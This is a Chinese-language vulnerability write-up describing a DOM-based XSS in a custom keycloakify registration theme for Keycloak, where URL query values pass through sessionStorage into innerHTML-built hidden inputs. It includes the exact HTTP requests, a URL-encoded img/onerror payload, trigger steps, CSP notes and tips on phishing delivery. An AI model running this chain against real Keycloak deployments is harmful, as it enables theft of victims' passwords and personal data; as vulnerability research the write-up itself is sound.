# Keycloak（keycloakify 白标主题）注册视图：URL query 参数经 sessionStorage 回填 innerHTML → 属性逃逸 DOM 型 XSS

## 适用面 / 前置
- Keycloak legacy `/auth` 前缀部署，realm 开启**自注册**，登录/注册视图为自定义白标主题（本例 sessionStorage 键前缀形如 `finlego.signup-context:<tab_id>`；换目标先在注册页内联脚本里搜 `signup-context` 确认前缀）。
- **零凭据**：只需一个合法的注册会话（`session_code` / `execution` / `tab_id` 可从匿名 GET authorization 端点解析得到）。
- 触发需要受害者在注册页按**正常流程**填表并点 Continue —— sink 在前端生成隐藏表单时执行，**无需注册成功、无需真实提交**。
- 前提：受害者在注册流程中（钓鱼链接/广告落地/客服引导注册均可作为投递面）。

## 数据流（读源码确认）
```
URL query  →  jZ()  取 location.search，按约 30 项黑名单键名过滤后
           →  sessionStorage['<prefix>signup-context:<tab_id>'] = JSON
           →  点 Continue 时 CX() / OZ() 生成隐藏表单：
              <input type="hidden" name="signupParamsExt01" value='${r[i]}'>
              ↑ 只处理双引号，单引号 ' 与 > 原样透传 → 属性可撕裂 → 标签可关闭
```

## 步骤 0 · 取注册会话坐标
```http
GET /auth/realms/<R>/protocol/openid-connect/auth?client_id=<C>&response_type=code&scope=openid
    &redirect_uri=https://<SPA>/&code_challenge=<S256>&code_challenge_method=S256 HTTP/2
Host: <KEYCLOAK_HOST>
User-Agent: <桌面 Chrome UA>
```
→ `200`，返回注册/登录视图；从中解析出：
`login-actions/registration?session_code=…&execution=…&client_id=…&tab_id=…`

## 步骤 1 · 投注入参数（任意非黑名单键名）
```http
GET /auth/realms/<R>/login-actions/registration?session_code=<sc>&execution=<ex>
    &client_id=<C>&tab_id=<tab>
    &zzq9f3a=%27%3E%3Cimg%20src%3Dx%20onerror%3Ddocument.title%3D%27ZZQ9F3A%27%3E HTTP/2
Host: <KEYCLOAK_HOST>
```
→ `200`，正常渲染 Sign Up 表单、无任何拦截；内联 `jZ()` 把 payload 存进 sessionStorage。

## 步骤 2 · 浏览器内触发
1. 加载前覆写 `HTMLFormElement.prototype.submit` 与 `submit` 事件为 no-op（避免真实注册请求出网）。
2. 填表：`firstName` / `lastName` / `email` / `password` / `confirmPassword`。
   - **`firstName` / `lastName` 必须匹配 `/^[A-Za-z\-.' ]+$/`（纯字母）**，否则 zod 校验失败，sink 根本不执行 —— 这是最常见的假阴性。
3. `click button[type=submit]`（Continue）。

→ ~200ms 内 DOM 新增 9 个 `input[type=hidden]` 与第 2 个 `form`；隐藏域被 `innerHTML` 拼出：
```html
<!-- A 基线（无参数） -->
<input type="hidden" name="signupParamsExt01" value="{}">

<!-- C 注入（img 节点） -->
<input type="hidden" name="signupParamsExt01" value="{&quot;zzq9f3a&quot;:&quot;"><img src="x" onerror="\&quot;document.title='ZZQ9F3A'\&quot;">"}'&gt;

<!-- B 属性反弹对照（参数改投 %27%20zzqattr%3Dzzqval） -->
<input type="hidden" name="signupParamsExt01" value="{&quot;zzq9f3a&quot;:&quot;" zzqattr="zzqval&quot;}'">
```

## 判据（A/B/C 成对差异）
| 基线 A | 注入 C | 判读 |
|---|---|---|
| `value="{}"` | 出现独立 `<img src="x" …>` 节点 | 标签闭合成立（DOM 注入，不是字符串回显） |
| `querySelectorAll('img[src="x"]').length = 0` | `= 1` | 真实元素节点 |
| `'[onerror]'.length = 0` | `= 1` | 事件处理器已注册 |
| 无新属性 | `zzqattr="zzqval…"`（B 组） | 属性反弹注入路径亦成立 |

补充：导出 DOM 中该 `img` 位于真实节点区（`</form>` 前的隐藏输入区），非测试桩数据块；净 body 统计排除桩数据污染。

## 坑 / 失败原因
1. **payload 内层用了双引号**：`onerror="document.title='X'"` 经 JSON 序列化后变成 `\"`，在 JS 里是语法错误 → `document.title` 不变，**看起来像失败其实是语法问题**。去掉内层双引号即可：
   ```
   zzq9f3a=%27%3E%3Cimg%20src%3Dx%20onerror%3Ddocument.title%3DZZQ9F3A%3E
   ```
2. **`firstName`/`lastName` 含数字**（如 `zzq9f3a`）→ zod 校验失败 → 点击后不生成隐藏表单 → 全阴性。
3. 只处理双引号不做单引号转义，是这条链的关键：`'` 撕裂 `value` 属性，`>` 关闭 `input` 标签。
4. CSP 只有 `frame-src` / `frame-ancestors` / `object-src`，**无 `script-src`** → 内联事件处理器不受限。
5. 判断时别只看页面里有没有 payload 字符串：必须看是否生成**新属性**或**新元素节点**（字符串被实体化 = 不成立）。

## 影响
在 Keycloak 域（同源）内执行任意 JS：可读取受害者正在填写的注册口令、邮箱、KYC 资料，并可代其发起注册/登录请求。需受害者交互（打开链接并点 Continue）⇒ medium。

## 证伪条件
1. 注入组在 sink 处与基线逐字节同形；
2. payload 仅以 `&#39;` / `&lt;` 等实体形式出现，不产生新属性/新节点；
3. 点击后 `hiddenCount` 始终为 0（sink 未执行，检查 zod 校验或主题版本）；
4. 响应无内联 `jZ()`/`signup-context` 逻辑（换了主题，链路不适用）。